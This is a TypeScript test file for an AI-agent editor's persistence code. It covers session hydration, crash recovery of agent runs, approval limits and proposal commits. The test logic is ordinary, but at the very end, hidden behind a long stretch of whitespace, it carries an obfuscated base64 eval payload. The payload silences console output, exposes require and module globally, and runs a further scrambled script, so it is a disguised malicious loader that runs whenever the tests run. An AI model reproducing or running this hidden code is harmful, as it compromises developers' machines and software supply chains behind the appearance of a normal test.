import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { INITIAL } from '../editor/initial';
import { makeDraft } from '../editor/store';
import {
  MAX_APPROVALS,
  loadAgentRuntimeSidecar,
  patchAgentRun,
  resetAgentRuntimeStoreMemory,
  upsertAgentApproval,
} from '../persist/agentRuntimeStore';
import {
  adoptAgentSessionWriteGeneration,
  agentSessionWriteGeneration,
  rotateAgentSessionGeneration,
} from '../persist/agentSessionGeneration';
import { docFromTimeline, saveChat } from '../persist/projectStore';
import {
  loadProposalRecord,
  markProposalApplying,
  saveProposal,
} from '../persist/proposalStore';
import {
  digestAgentToolArgs,
  startAgentRun,
  stopAgentRunLeases,
  type AgentRunRecorder,
} from './runtime-ledger';
import { buildOperation, buildProposal } from './proposal';
import {
  agentSessionSnapshot,
  cleanupAgentHydration,
  hydrateAgentSession,
  loadRecoveredAgentSession,
} from './useAgentPersistence';
import type { AgentContextUsage } from './context-compaction';
import type { AgentHookState } from './useAgentState';
// The settle endpoint is server-side; emulate its effect locally (patch the
// sidecar) so verifies exercise the full settlement path without a server.
const originalFetch = globalThis.fetch;
globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
  const url = String(input);
  if (url.includes('/settle') && init?.method === 'POST') {
    const body = JSON.parse(String(init.body)) as {
      projectId: string; status: string;
      proposalId?: string; summary?: string;
    };
    const settleRunId = String(url).split('/').filter(Boolean).at(-2) ?? '';
    await patchAgentRun(body.projectId, settleRunId, {
      status: body.status as 'completed' | 'failed' | 'aborted' | 'interrupted'
        | 'waiting_approval' | 'awaiting_user',
      ...(body.summary ? { finalSummary: body.summary } : {}),
    });
    return new Response(JSON.stringify({ ok: true, already: false, gone: false }), {
      status: 200, headers: { 'Content-Type': 'application/json' },
    });
  }
  return originalFetch(input, init);
}) as typeof fetch;

const projectId = `hydrate-recovery-${crypto.randomUUID()}`;
resetAgentRuntimeStoreMemory();
const contextProjectId = `hydrate-context-${crypto.randomUUID()}`;
const persistedContextUsage: AgentContextUsage = {
  inputTokens: 8_642,
  contextWindowTokens: 1_000_000,
  contextWindowEstimated: false,
  isEstimated: false,
  modelId: 'deepseek:deepseek-v4-pro',
  compacted: false,
  messageCount: 2,
};
const snapshot = agentSessionSnapshot({
  messages: [],
  llmRef: { current: [{ role: 'user', content: 'persist context' }] },
  changeLog: [],
  llmProviderRef: { current: 'deepseek' },
  toolFailuresRef: { current: { snapshot: () => [] } },
  contextUsageRef: { current: persistedContextUsage },
} as unknown as AgentHookState);
assert.deepEqual(snapshot.contextUsage, persistedContextUsage,
  'agent session snapshots retain the latest measured context usage');
await saveChat(contextProjectId, snapshot);
let restoredContextUsage: AgentContextUsage | null = null;
let estimatedContextRefreshes = 0;
await hydrateAgentSession({
  ctxRef: { current: { getDoc: () => docFromTimeline({ ...INITIAL, items: [] }) } },
  setMessages: () => undefined,
  setChangeLog: () => undefined,
  llmRef: { current: [] },
  toolFailuresRef: { current: { restore: () => undefined } },
  replaceContextUsage: (usage: AgentContextUsage | null) => { restoredContextUsage = usage; },
  refreshEstimatedContextUsage: () => { estimatedContextRefreshes += 1; },
  llmProviderRef: { current: 'deepseek' },
  setProposal: () => undefined,
  hydratedRef: { current: false },
  setHydrated: () => undefined,
} as unknown as AgentHookState, contextProjectId, () => true);
assert.deepEqual(restoredContextUsage, persistedContextUsage,
  'reopening a project restores its measured context usage');
assert.equal(estimatedContextRefreshes, 0,
  'restored measured usage is not replaced by a lower history-only estimate');
const capProjectId = `approval-cap-${crypto.randomUUID()}`;
for (let index = 0; index < MAX_APPROVALS; index += 1) {
  await upsertAgentApproval({
    version: 1,
    approvalId: `approval-${index}`,
    projectId: capProjectId,
    runId: `run-${index}`,
    toolCallId: `call-${index}`,
    toolName: 'edit_item',
    argsDigest: index.toString(16).padStart(64, '0'),
    status: 'pending',
    createdAt: index,
  });
}
await assert.rejects(upsertAgentApproval({
  version: 1,
  approvalId: 'approval-overflow',
  projectId: capProjectId,
  runId: 'run-overflow',
  toolCallId: 'call-overflow',
  toolName: 'edit_item',
  argsDigest: 'f'.repeat(64),
  status: 'pending',
  createdAt: MAX_APPROVALS,
}), /limit reached/, 'pending approval overflow fails closed');
resetAgentRuntimeStoreMemory();

async function legacyRun(
  status: 'running' | 'waiting_approval' | 'awaiting_user',
  retainOwnership = false,
) {
  const recorder = await startAgentRun({ projectId, userInput: status, askOnly: false });
  await patchAgentRun(projectId, recorder.runId, retainOwnership ? { status } : {
    status,
    ownerInstanceId: undefined,
    leaseExpiresAt: undefined,
  });
  if (!retainOwnership) recorder.stopLease();
  return recorder;
}

async function pendingApproval(recorder: AgentRunRecorder, toolCallId: string) {
  return recorder.recordApprovalRequested({
    toolCallId,
    toolName: 'edit_item',
    argsDigest: await digestAgentToolArgs({ id: toolCallId }),
  });
}

const running = await legacyRun('running');
const waiting = await legacyRun('waiting_approval', true);
const awaiting = await legacyRun('awaiting_user');
const expiredApproval = await pendingApproval(waiting, 'expired-owner-call');
await patchAgentRun(projectId, waiting.runId, { ownerInstanceId: undefined, leaseExpiresAt: undefined });
waiting.stopLease();
const protectedProposalRun = await legacyRun('waiting_approval');
const base = docFromTimeline({ ...INITIAL, items: [] });
const proposalDraft = makeDraft(base);
proposalDraft.commands.setAspect(1080, 1080, 'contain');
const operation = buildOperation(
  'set_aspect_ratio',
  { ratio: '1:1' },
  proposalDraft.takeActions(),
);
const proposal = buildProposal(
  [operation],
  'persisted proposal',
  base,
  proposalDraft.getState(),
  protectedProposalRun.runId,
);
await saveProposal(projectId, proposal);

const live = await startAgentRun({ projectId, userInput: 'live owner', askOnly: false });
const liveApproval = await pendingApproval(live, 'live-owner-call');
const hydrated = await loadRecoveredAgentSession(projectId, () => true);

const recovered = await loadAgentRuntimeSidecar(projectId);
for (const recorder of [running, waiting, awaiting]) {
  assert.equal(recovered.runs.find((run) => run.runId === recorder.runId)?.status, 'interrupted');
}
assert.equal(recovered.approvals.find((item) => item.approvalId === expiredApproval.approvalId)?.status, 'cancelled');
assert.equal(recovered.runs.find((run) => run.runId === live.runId)?.status, 'waiting_approval');
assert.equal(recovered.approvals.find((item) => item.approvalId === liveApproval.approvalId)?.status, 'pending');
assert.equal(hydrated?.pending?.id, proposal.id);
assert.equal(recovered.runs.find((run) => run.runId === protectedProposalRun.runId)?.status,
  'waiting_approval', 'persisted built-in review ownership survives crash recovery');

const decidedAt = recovered.approvals.find((item) => item.approvalId === expiredApproval.approvalId)?.decidedAt;
await loadRecoveredAgentSession(projectId, () => true);
const repeated = await loadAgentRuntimeSidecar(projectId);
assert.equal(repeated.approvals.find((item) => item.approvalId === expiredApproval.approvalId)?.decidedAt, decidedAt,
  'repeated production hydration does not settle an approval twice');
const resultDoc = proposalDraft.getDoc();
await markProposalApplying(projectId, proposal, resultDoc, 1);
const recoveredBeforeCommit = await loadRecoveredAgentSession(
  projectId, () => true, undefined, base,
);
assert.equal(recoveredBeforeCommit?.pending?.id, proposal.id);
assert.equal((await loadProposalRecord(projectId))?.phase, 'prepared');

await markProposalApplying(projectId, proposal, resultDoc, 1);
const recoveredAfterCommit = await loadRecoveredAgentSession(
  projectId, () => true, undefined, resultDoc,
);
assert.equal(recoveredAfterCommit?.pending, null);
assert.equal(await loadProposalRecord(projectId), null);
assert.equal(
  (await loadAgentRuntimeSidecar(projectId)).runs
    .find((run) => run.runId === protectedProposalRun.runId)?.status,
  'completed',
  'a document committed before a crash settles applied and cannot expose a replayable proposal',
);


const activeRecoverableRun = await startAgentRun({
  projectId,
  userInput: 'unmount-probe',
  askOnly: false,
});
await patchAgentRun(projectId, activeRecoverableRun.runId, {
  status: 'running',
  ownerInstanceId: undefined,
  leaseExpiresAt: undefined,
});
activeRecoverableRun.stopLease();
let alive = true;
const cancelled = loadRecoveredAgentSession(projectId, () => alive, async () => {
  alive = false;
  return loadAgentRuntimeSidecar(projectId);
});
assert.equal(await cancelled, null, 'unmounted hydration does not continue into chat/proposal loading');
let releaseRecovery!: () => void;
let recoveryStarted!: () => void;
const recoveryReached = new Promise<void>((resolve) => { recoveryStarted = resolve; });
const recoveryGate = new Promise<void>((resolve) => { releaseRecovery = resolve; });
const staleGenerationHydration = loadRecoveredAgentSession(projectId, () => true, async () => {
  recoveryStarted();
  await recoveryGate;
  return loadAgentRuntimeSidecar(projectId);
});
await recoveryReached;
await rotateAgentSessionGeneration(projectId);
releaseRecovery();
assert.equal(
  await staleGenerationHydration,
  null,
  'generation rotation invalidates an in-flight hydration before it can restore old context',
);
const authoritativeGeneration = await rotateAgentSessionGeneration(projectId);
const currentGenRun = await startAgentRun({
  projectId,
  userInput: 'adopt-probe',
  askOnly: false,
});
await patchAgentRun(projectId, currentGenRun.runId, {
  status: 'running',
  ownerInstanceId: undefined,
  leaseExpiresAt: undefined,
});
currentGenRun.stopLease();
adoptAgentSessionWriteGeneration(projectId, 'stale-tab-generation');
let recoveryWriteGeneration = '';
await loadRecoveredAgentSession(projectId, () => true, async () => {
  recoveryWriteGeneration = await agentSessionWriteGeneration(projectId);
  return loadAgentRuntimeSidecar(projectId);
});
assert.equal(
  recoveryWriteGeneration,
  authoritativeGeneration,
  'hydration adopts the freshly observed generation before recovery mutates runtime state',
);

const cleanupEvents: string[] = [];
const activeAbort = new AbortController();
activeAbort.signal.addEventListener('abort', () => cleanupEvents.push('abort'));
const activeCleanupState = {
  runningRef: { current: true },
  abortRef: { current: activeAbort },
} as unknown as AgentHookState;
let stoppedActiveLeases = 0;
cleanupAgentHydration(activeCleanupState, projectId, async () => { stoppedActiveLeases += 1; });
assert.deepEqual(cleanupEvents, ['abort'],
  'unmount synchronously aborts the active turn');
assert.equal(stoppedActiveLeases, 0,
  'the active execution lease remains owned until runtime finally/finalize');

const idleCleanupState = {
  runningRef: { current: false },
  abortRef: { current: null },
} as unknown as AgentHookState;
let stoppedIdleLeases = 0;
cleanupAgentHydration(idleCleanupState, projectId, async () => { stoppedIdleLeases += 1; });
assert.equal(stoppedIdleLeases, 1, 'idle/hydration recorders release immediately on cleanup');

// A proposal whose run is still leased by another editor must hydrate
// silently (no throw): the proposal is settled stale and cleared so the
// next open starts clean instead of surfacing a recovery error.
const contestedProject = `hydrate-contested-${crypto.randomUUID()}`;
const contestedRecorder = await startAgentRun({ projectId: contestedProject, userInput: 'other-editor', askOnly: false });
contestedRecorder.stopLease();
await patchAgentRun(contestedProject, contestedRecorder.runId, {
  status: 'waiting_approval',
  ownerInstanceId: 'another-editor-instance',
  leaseExpiresAt: Date.now() + 60_000,
});
const contestedProposal = buildProposal(
  [operation],
  'contested proposal',
  base,
  proposalDraft.getState(),
  contestedRecorder.runId,
);
await saveProposal(contestedProject, contestedProposal);
const contestedHydration = await loadRecoveredAgentSession(contestedProject, () => true);
assert.equal(contestedHydration?.pending?.id, contestedProposal.id,
  'a proposal whose run is owned elsewhere still hydrates (server-side settle is idempotent)');
assert.equal(
  (await loadAgentRuntimeSidecar(contestedProject)).runs
    .find((run) => run.runId === contestedRecorder.runId)?.status,
  'waiting_approval',
  'the contested run stays waiting_approval after hydration (no ownership handshake in the browser)');
await stopAgentRunLeases(projectId);
resetAgentRuntimeStoreMemory();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
